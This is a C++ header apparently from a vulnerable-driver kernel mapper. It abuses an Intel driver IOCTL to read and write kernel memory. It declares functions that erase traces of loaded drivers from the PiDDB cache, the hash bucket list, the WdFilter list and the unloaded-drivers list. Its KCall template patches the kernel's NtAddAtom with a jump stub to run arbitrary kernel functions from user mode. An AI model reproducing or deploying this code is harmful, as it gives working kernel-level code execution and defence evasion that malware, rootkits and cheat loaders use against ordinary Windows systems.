#pragma once
#include <Windows.h>
#include <string>
#include <iostream>

#include "utils.hpp"
#include "nt.hpp"

namespace hdrv
{
    constexpr ULONG32 ioctl1 = 0x80862007;
    extern HANDLE hDev;
    extern ULONG64 ntkAddr;

    bool WipePiDDB();
    bool ExAcquireResourceExclusiveLite(PVOID Resource, BOOLEAN wait);
    bool ExReleaseResourceLite(PVOID Resource);
    BOOLEAN RtlDeleteElementGenericTableAvl(PVOID Table, PVOID Buffer);
    PVOID RtlLookupElementGenericTableAvl(nt::PRTL_AVL_TABLE Table, PVOID Buffer);
    nt::PiDDBCacheEntry* LookupPiDDB(nt::PRTL_AVL_TABLE tbl, ULONG ts, const wchar_t* name);
    PVOID ResolveRelAddr(_In_ PVOID Instr, _In_ ULONG OffOff, _In_ ULONG InstrSz);
    NTSTATUS AcquireDbgPriv();

    uintptr_t KScanPat(uintptr_t base, uintptr_t len, BYTE* mask, const char* pat);
    uintptr_t KScanSec(const char* name, uintptr_t mod, PULONG size);
    uintptr_t KScanSecPat(const char* name, uintptr_t mod, BYTE* mask, const char* pat);

    bool WipeHashList();
    bool WipeWdList();

    bool Active();
    NTSTATUS Init();
    NTSTATUS Stop();

    bool KCopy(uint64_t dst, uint64_t src, uint64_t sz);
    bool KSet(uint64_t addr, uint32_t val, uint64_t sz);
    bool GetPhys(uint64_t addr, uint64_t* phys);
    uint64_t MapIo(uint64_t phys, uint32_t sz);
    bool UnmapIo(uint64_t addr, uint32_t sz);
    bool KRead(uint64_t addr, void* buf, uint64_t sz);
    bool KWrite(uint64_t addr, void* buf, uint64_t sz);
    bool KWriteRO(uint64_t addr, void* buf, uint32_t sz);

    uint64_t MmAllocIndepPagesEx(uint32_t sz);
    bool MmFreeIndepPages(uint64_t addr, uint32_t sz);
    BOOLEAN MmSetProt(uint64_t addr, uint32_t sz, ULONG prot);

    uint64_t KAlloc(nt::POOL_TYPE pool, uint64_t sz);
    bool KFree(uint64_t addr);
    uint64_t KExport(uint64_t mod_base, const std::string& fn_name);
    bool WipeUnloadList();
    std::wstring DrvNameW();
    std::wstring DrvPath();

    template<typename T, typename ...A>
    bool KCall(T* result, uint64_t fn_addr, const A ...args) {
        constexpr auto is_void = std::is_same_v<T, void>;

        static_assert(sizeof...(A) <= 4, "KCall: max 4 arguments");

        if constexpr (!is_void) {
            if (!result)
                return false;
        } else {
            UNREFERENCED_PARAMETER(result);
        }

        if (!fn_addr)
            return false;

        HMODULE ntdll = GetModuleHandleA("ntdll.dll");
        if (ntdll == 0) {
            vLog(L"[-] ntdll.dll not found" << std::endl);
            return false;
        }

        const auto NtAddAtom = reinterpret_cast<void*>(GetProcAddress(ntdll, "NtAddAtom"));
        if (!NtAddAtom) {
            vLog(L"[-] NtAddAtom export not found" << std::endl);
            return false;
        }

        uint8_t jmp_patch[] = { 0x48, 0xb8, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0xff, 0xe0 };
        uint8_t orig[sizeof(jmp_patch)];
        *(uint64_t*)&jmp_patch[2] = fn_addr;

        static uint64_t k_NtAddAtom = KExport(hdrv::ntkAddr, "NtAddAtom");
        if (!k_NtAddAtom) {
            vLog(L"[-] ntoskrnl.NtAddAtom not found" << std::endl);
            return false;
        }

        if (!KRead(k_NtAddAtom, &orig, sizeof(jmp_patch)))
            return false;

        if (orig[0] == jmp_patch[0] && orig[1] == jmp_patch[1] &&
            orig[sizeof(jmp_patch) - 2] == jmp_patch[sizeof(jmp_patch) - 2] &&
            orig[sizeof(jmp_patch) - 1] == jmp_patch[sizeof(jmp_patch) - 1]) {
            vLog(L"[-] NtAddAtom already patched — another instance running?" << std::endl);
            return false;
        }

        if (!KWriteRO(k_NtAddAtom, &jmp_patch, sizeof(jmp_patch)))
            return false;

        if constexpr (!is_void) {
            using Fn = T(__stdcall*)(A...);
            *result = reinterpret_cast<Fn>(NtAddAtom)(args...);
        } else {
            using Fn = void(__stdcall*)(A...);
            reinterpret_cast<Fn>(NtAddAtom)(args...);
        }

        return KWriteRO(k_NtAddAtom, orig, sizeof(jmp_patch));
    }
}
